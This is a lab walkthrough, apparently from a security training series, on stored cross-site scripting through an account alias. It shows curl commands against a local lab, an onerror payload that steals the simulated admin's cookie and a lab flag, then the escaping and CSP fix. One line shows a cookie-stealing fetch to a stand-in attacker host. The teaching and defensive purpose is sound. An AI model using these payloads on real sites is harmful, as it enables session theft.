# Alias Attack: renaming an account to steal an admin session

**Stored cross-site scripting · CWE-79 · OWASP A05:2025 Injection**

In 2005 the Samy worm added over a million MySpace friends in under a day, using
script stored in one user's profile. That is stored XSS: the payload is saved
once and runs in the browser of everyone who views it. In this lab, the viewer
who matters is an admin.

## The target

You can give each of your accounts an alias, and the morning brief lists your
accounts under those aliases. If something looks wrong, you can ask an admin to
review your brief.

## Finding it

I start with a tag that does no harm, because it answers two questions in one
request:

```bash
curl -s -b jar -d 'account_id=1&alias=<b>bold</b>' http://127.0.0.1:8765/alias
curl -s -b jar -D - http://127.0.0.1:8765/brief
```

The `<b>` comes back as markup instead of `&lt;b&gt;`, so the alias is not
escaped. The response headers have no `Content-Security-Policy`, so nothing
stops a script once it is in the page. Either one alone is a weakness. Both
together make it exploitable.

## Exploiting it

```bash
curl -s -b jar --data-urlencode 'account_id=1' \
  --data-urlencode 'alias=<img src=x onerror=alert(document.cookie)>' \
  http://127.0.0.1:8765/alias
curl -s -b jar -X POST http://127.0.0.1:8765/brief/report
# The admin's browser ran script from your brief, and the admin's cookie went
# with it: admin_session=SSLAB{xss-62b9044361a26ba7}
```

I used an `onerror` handler instead of `<script>` out of habit. Handlers also run
when markup is inserted with `innerHTML`, where `<script>` tags do not, so it is
the payload that works in more places. In a real attack, `alert` becomes
`fetch('https://attacker.invalid/?c='+document.cookie)`. An `HttpOnly` cookie
would block that one theft, but the script can still do anything the admin can
do on the page. That is why `HttpOnly` is not the fix.

## Why it worked

```python
items = "".join(f"<li>{alias}: ${value:,.2f}</li>" for alias, value in rows)
```

User text is joined into HTML with no escaping, and the page sends no policy
that would limit what injected markup can do.

## The fix, and proving it

The patched lab uses two layers:

1. **Escape on output.** `html.escape(alias)` turns `<` into `&lt;`, so the alias
   is shown as text. This is the fix.
2. **A Content-Security-Policy** of `default-src 'none'; style-src
   'unsafe-inline'`. With no `script-src`, no script runs at all, inline
   handlers included. This is defence in depth that catches the escape someone
   forgets next year.

With `--patch xss` the admin reports "Nothing on it ran." The lab's admin is
simulated: it parses the page like a browser and counts script as run unless the
CSP would block it. That keeps the lab to Python's standard library while
judging the same thing a real browser would.

## How I'd write it up

**High.** One low-privileged user gets script running in an admin's session
with one request and one click from the admin. Remediation: context-aware output
encoding everywhere user text reaches HTML, a strict CSP, and `HttpOnly` and
`SameSite` on session cookies.

## In the real StonkSmith

The real morning brief is an HTML file built from text scraped from broker
sites, which is attacker-controlled in the same way an alias is. Every scraped
string goes through `html.escape` in
[`etc/brief_html.py`](../../src/stonksmith/etc/brief_html.py), and the page
carries a CSP that allows no script.
[`test_brief_runs_nothing_even_unescaped.py`](../../tests/test_brief_runs_nothing_even_unescaped.py)
tests the CSP on its own: it feeds an unescaped payload through and asserts the
policy still blocks it. Full details are in the
[spoiler write-up](../../lab/writeups/04-alias-attack-stored-xss.md).

[← Report Card](03-report-card-path-traversal.md) ·
[Next: Neighbour's Ledger →](05-neighbours-ledger-idor.md) ·
[All walkthroughs](README.md)
